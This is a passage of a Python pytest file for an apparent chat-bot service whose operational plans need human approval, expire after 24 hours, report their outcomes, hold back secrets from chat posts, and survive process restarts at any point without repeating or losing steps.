    world.plans.run(name)
    assert world.chat.posts == [
        ("oc_group", "Plan 1a is done. The details could not be posted.", [("ou_alex", "Alex")], None)]
    assert world.plans.look_after() == []


def test_a_stuck_plan_whose_reason_holds_a_key_calls_the_approver_in_its_chat(world):
    world.store.set("private_chat", "oc_private")
    world.registry["publish"].fails |= {"verify": Failed(f"password = '{SECRET}'"), "undo": Failed("still open")}
    world.plans.run(approved(world, "publish"))
    assert [(chat_id, text, mention) for chat_id, text, mention, _ in world.chat.posts[1:]] == [
        ("oc_group", "Plan 1a is stuck. The details could not be posted.", [("ou_sam", "Sam"), ("ou_alex", "Alex")])]


@pytest.mark.parametrize("fails, how", [({}, "is done"), ({"verify": Failed("no answer")}, "was undone")])
def test_an_end_that_the_turns_could_not_tell_reaches_the_approver(world, fails, how):
    world.store.set("private_chat", "oc_private")
    world.registry["publish"].fails |= fails
    name = approved(world, "publish")
    world.plans._report = lambda plan, outcome: world.plans.not_told(plan)      # its post was refused
    refuses(world, "oc_group", "oc_private")
    world.plans.run(name)
    assert rounds(world, hours=0.2) <= 8 * 2 and world.chat.posts == []
    refuses(world, "oc_group")
    rounds(world, hours=0.25)
    assert [(chat_id, text) for chat_id, text, *_ in world.chat.posts] == [
        ("oc_private", f"Plan 1a {how}. The details could not be posted.")]


def test_what_ran_without_approval_is_named_and_nothing_else(world):
    """Nobody has seen such a plan, so these words are the first that people read of it."""
    world.registry["note"] = Fake("note", world.log, approval="never", stage=0)      # nobody has to agree to that
    name = world.propose("note", "open", "restart", asked_by="ou_sam", files={"a": "1\n"}).name
    assert world.plans.unapproved(world.store.plan(name)) == ""
    world.registry["restart"].fails["check"] = Failed("web is not running")
    world.plans.run(name)
    first = "Plan 1a, asked by ou_alex, after a message of ou_sam, ran without approval"
    assert world.plans.unapproved(world.store.plan(name)) == f"{first}: Open."
    del world.registry["open"]             # the extensions file is another one after a restart
    assert world.plans.unapproved(world.store.plan(name)) == f"{first}: open."
    world.plans.run(other := approved(world, "publish"))
    assert state(world, other) == "done" and world.plans.unapproved(world.store.plan(other)) == ""


@pytest.mark.parametrize("cause", ["the process ended", "nobody could tell"])
def test_what_needed_no_approval_begins_soon_or_not_at_all(world, cause):
    """Hours later a restart can hit people in a call."""
    name = world.propose("restart", asked_by="ou_sam", task=world.task(asked_by="ou_sam")).name
    if cause == "nobody could tell":
        world.registry["restart"].fails["check"] = Waiting("GitHub cannot be reached at the moment")
        world.plans.run(name)
        world.registry["restart"].fails.clear()
    world.now += 1801
    world.plans.run(name)
    _, text, mention, _ = world.chat.posts[-1]
    assert text == "Plan 1a did not begin in time, so nothing was done. Ask again if it is still needed."
    assert mention == [("ou_sam", "Sam")] and world.log == [] and state(world, name) == "undone"
    assert task_of(world, name) == ("planned", "plan 1a did not begin in time")


def test_a_plan_that_has_begun_or_was_approved_may_take_longer(world):
    world.registry["restart"].fails["verify"] = Waiting("web does not answer yet")
    world.registry["restart"].limit = 7200
    begun, agreed = world.propose("restart", asked_by="ou_sam").name, approved(world, "publish")
    world.plans.run(begun)
    world.now += 1801
    for name in (begun, agreed):
        world.plans.run(name)
    assert state(world, agreed) == "done" and "undone" not in state(world, begun)


@pytest.mark.parametrize("fails, end", [({}, "done"), ({"verify": Failed("no answer")}, "undone")])
def test_after_its_plan_a_task_still_waits_for_whom_it_had_asked(world, fails, end):
    """The question is older than the plan, and the answer still counts."""
    task = world.task()
    world.store.add_wait(task.number, "ou_alex", "oc_group", "Which address?", world.now + 86400)
    world.registry["publish"].fails |= fails
    name = approved(world, "publish", task=task)
    world.plans.run(name)
    assert state(world, name) == end and task_of(world, name) == ("waiting", "Alex: Which address?")


def test_an_end_without_a_model_says_too_that_nobody_approved_it(world):
    world.registry["restart"].fails["verify"] = Waiting("web does not answer yet")
    name = world.propose("restart", asked_by="ou_sam", task=world.task(asked_by="ou_sam")).name
    world.plans.run(name)
    world.halted = True
    world.plans.run(name)
    first, second, *_ = world.chat.posts[-1][1].split("\n\n")
    assert first == "Plan 1a, asked by Sam, ran without approval: Restart." and second == "Plan 1a was stopped."


def test_the_line_for_an_end_that_cannot_be_posted_says_too_that_nobody_approved_it(world):
    world.plans._report = lambda plan, outcome: world.plans.not_told(plan)
    world.plans.run(world.propose("restart", asked_by="ou_sam").name)
    assert world.chat.posts[-1][1] == "Plan 1a is done. It ran without approval. The details could not be posted."


@pytest.mark.parametrize("restarts", [False, True])
def test_a_plan_that_nobody_approved_says_once_that_it_has_expired(world, restarts):
    """Friday's plan is still waited for on Monday otherwise, and nobody asks again."""
    world.chat.people["oc_group"]["ou_kim"] = "Kim"
    session = world.store.add_session("oc_group").id
    world.propose("publish", task=world.task(asked_by="ou_kim"), session=session)
    world.chat.posts.clear()
    world.now += 24 * 3600 + 1
    names = world.plans.look_after()
    if restarts:                           # the process ended before it could say it
        world.restart()
        names = world.plans.look_after()
    assert names == ["1a"] and state(world, "1a") == "expired"
    world.plans.run("1a")
    assert [(chat_id, text, mention) for chat_id, text, mention, _ in world.chat.posts] == [(
        "oc_group", "Plan 1a was not approved within 24 hours and has expired. Mention me and ask again if it is still "
        "needed.", [("ou_kim", "Kim"), ("ou_alex", "Alex")])]
    assert world.store.session_of_sent("om_bot2") == session
    assert world.plans.look_after() == [] and task_of(world, "1a") == ("needs approval", "plan 1a has expired")


def test_a_plan_that_expires_names_the_older_one_that_goes_on(world):
    task = world.task()
    world.plans.run(world.propose(operations=[wait_for("ou_alex", "the port")], task=task).name)
    world.propose("publish", task=task)
    world.now += 24 * 3600 + 1
    world.plans.look_after()
    world.plans.run("1b")
    assert world.chat.posts[-1][1] == ("Plan 1b was not approved within 24 hours and has expired. Plan 1a goes on. "
                                       "Mention me and ask again if it is still needed.")


def test_a_plan_names_who_asked_first_and_whose_message_led_to_it(world):
    """Kim wanted it, and the answer of Alex made a plan of it."""
    world.chat.people["oc_group"]["ou_kim"] = "Kim"
    plan = world.propose("publish", task=world.task(asked_by="ou_kim"), asked_by="ou_alex")
    assert world.chat.posts[0][1].startswith("Plan 1a, asked by Kim, after a message of Alex: publish port 8080\n")
    assert plan.asked_by == "ou_alex"
    world.plans.not_told(world.store.change_plan("1a", state="done"))
    assert world.chat.posts[-1][2] == [("ou_kim", "Kim"), ("ou_alex", "Alex")]


def test_a_message_that_nobody_can_get_does_not_hold_up_the_others(world):
    world.registry["publish"].fails |= {"verify": Failed("no answer"), "undo": Failed("still open")}
    name = approved(world, "publish")
    refuses(world, "oc_group", "oc_private")
    world.plans.run(name)
    assert 0 < rounds(world, hours=1) <= 12 * 6         # the text and the line there, the line in private
    del world.chat._post
    rounds(world, hours=0.25)
    assert [text.split("\n")[0] for _, text, *_ in world.chat.posts] == ["Plan 1a is stuck."]


@pytest.mark.parametrize("prepare, told", [
    (lambda world: world.propose("publish"),
     "Plan 1a needs your approval. It could not be posted. To drop it: reject 1a"),
    (lambda world: world.plans.run(world.propose(operations=[wait_for("ou_alex", "the port")]).name),
     "Plan 1a waits for an answer from Alex. The question could not be posted."),
], ids=["plan", "question"])
def test_the_approver_hears_of_a_plan_or_a_question_that_nobody_can_see(world, prepare, told):
    world.store.set("private_chat", "oc_private")
    refuses(world, "oc_group")
    prepare(world)
    assert rounds(world, hours=1) <= 4 * 6              # every ten minutes, not every 30 seconds
    assert [(chat_id, text) for chat_id, text, *_ in world.chat.posts] == [("oc_private", told)]
    del world.chat._post
    rounds(world, hours=0.25)
    assert [chat_id for chat_id, *_ in world.chat.posts] == ["oc_private", "oc_group"]      # still wanted there


def test_a_plan_that_nobody_could_see_can_be_rejected_so_that_the_older_one_goes_on(world):
    task = waits_for_alex(world)
    refuses(world, "oc_group")
    world.propose("publish", task=task)
    world.store.answer_wait(1, "ou_alex", "om_5")
    assert decide(world, "reject 1b") == ("Plan 1b is rejected. Plan 1a goes on.", None)
    rounds(world, hours=0.1)
    assert state(world, "1a") == "done"


# a restart at any point

class Died(BaseException):
    """The process ends here. No code of the service catches it."""


class OneKeyOnce(Chat):
    """Like Feishu itself: the same key gives the first message again."""

    def __init__(self):
        super().__init__()
        self.keys = {}

    def _post(self, chat_id, text, key, *args):
        if key not in self.keys:
            self.keys[key] = super()._post(chat_id, text, key, *args)
        return self.keys[key]


def dies_at(world, point):
    """The process dies right before the call number `point` that leaves a trace. Right after the call
    before it would be the same: nothing in between is kept."""
    count = iter(range(10 ** 6))

    def cut(method):
        def call(*args, **kwargs):
            if next(count) == point:
                raise Died
            return method(*args, **kwargs)
        return call

    writes = ["set", "add_plan", "change_plan", "change_task", "mark_sent", "add_message", "start_step",
              "finish_step", "undo_step", "add_wait", "answer_wait"]
    for owner, names in [(world.store, writes), (world.chat, ["send", "send_file"]), (world.plans, ["_report"]),
                         (world.registry["publish"], ["run", "undo"])]:
        for name in names:
            setattr(owner, name, cut(getattr(owner, name)))


def live(world, stop):
    """What the people and the service do until all is quiet. It goes on from wherever things are."""
    if not world.store.newest_plan(1):
        world.propose(task=world.store.task(1), files={"a.txt": "x\n" * 58}, before={}, operations=[
            wait_for("ou_alex", "the address"), {"name": "publish", "args": {}}])
    for _ in range(6):
        if state(world, "1a") == "proposed" and "1a" in world.chat.keys:
            decide(world, "approve 1a")
        if "1a:question:0" in world.chat.keys:
            world.halted = stop
            world.store.answer_wait(1, "ou_alex", "om_5")
        for name in world.plans.look_after():
            world.plans.run(name)
        world.now += 30


@pytest.mark.parametrize("fails", [{}, {"undo": Failed("still open")}])
def test_a_restart_at_any_point_while_a_plan_is_replaced(tmp_path, fails):
    """Plan 1a has published something and waits for Alex, then plan 1b takes its place."""
    point, died = 0, True
    while died:
        world = World(tmp_path / f"{point}.db", OneKeyOnce())
        world.registry["publish"].fails |= fails
        task = world.task()
        world.plans.run(approved(world, task=task, operations=[{"name": "publish", "args": {}}, wait_for("ou_alex", "the port")]))
        dies_at(world, point)
        for again in (False, True):
            try:
                if not world.store.plan("1b"):
                    world.propose("restart", task=task)
                until_quiet(world)
                if state(world, "1b") == "proposed":
                    assert "undo publish" not in world.log, point
                    decide(world, "approve 1b")
                until_quiet(world)
                died = again
                break
            except Died:
                for thing in (world.chat, world.registry["publish"]):
                    for name in ("send", "send_file", "run", "undo"):
                        vars(thing).pop(name, None)
                world.restart()
        assert (state(world, "1a"), state(world, "1b")) == (("stuck", "undone") if fails else ("replaced", "done")), point
        assert world.log.count("run publish") == 1 and world.log.count("run restart") == (not fails), point
        assert {"1b", "1b:report", "1a:stuck" if fails else "1a:report"} <= world.chat.keys.keys(), point
        assert world.plans.look_after() == [], point
        world.store.close()
        point += 1
    assert point > 20


@pytest.mark.parametrize("fails, stop, ending", [
    ({}, False, "done"), ({}, True, "undone"), ({"verify": Failed("no answer")}, False, "undone"),
    ({"verify": Failed("no answer"), "undo": Failed("still open")}, False, "stuck"),
])
def test_a_restart_at_any_point_repeats_and_loses_nothing(tmp_path, fails, stop, ending):
    point, died = 0, True
    while died:
        world = World(tmp_path / f"{point}.db", OneKeyOnce())
        world.task()
        world.registry["publish"].fails |= fails
        dies_at(world, point)
        try:
            live(world, stop)
            died = False
        except Died:
            for thing in (world.chat, world.registry["publish"]):
                for name in ("send", "send_file", "run", "undo"):
                    vars(thing).pop(name, None)
            world.restart()
            live(world, stop)
        # An operation that was cut off before it did anything counts as failed: it is never run again.
        asked, ran = world.store.wait(1, "ou_alex") is not None, world.log.count("run publish")
        assert ran <= 1, point
        assert sorted(world.chat.keys) == ["1a", "1a.diff", *["1a:question:0"] * asked, "1a:stuck" if world.registry["publish"].fails.get("undo") and asked else "1a:report"], point
        assert state(world, "1a") == (ending if asked and (ran or ending != "done") else "undone"), point
        for told in [text for _, _, text in world.reports] or [world.chat.posts[-1][1]]:
            assert world.outbox.named(world.store.get("outcome:1a"), "oc_group") in world.outbox.named(
                told, "oc_group"), point
        assert world.plans.look_after() == [], point
        world.store.close()
        point += 1
    assert point > 30
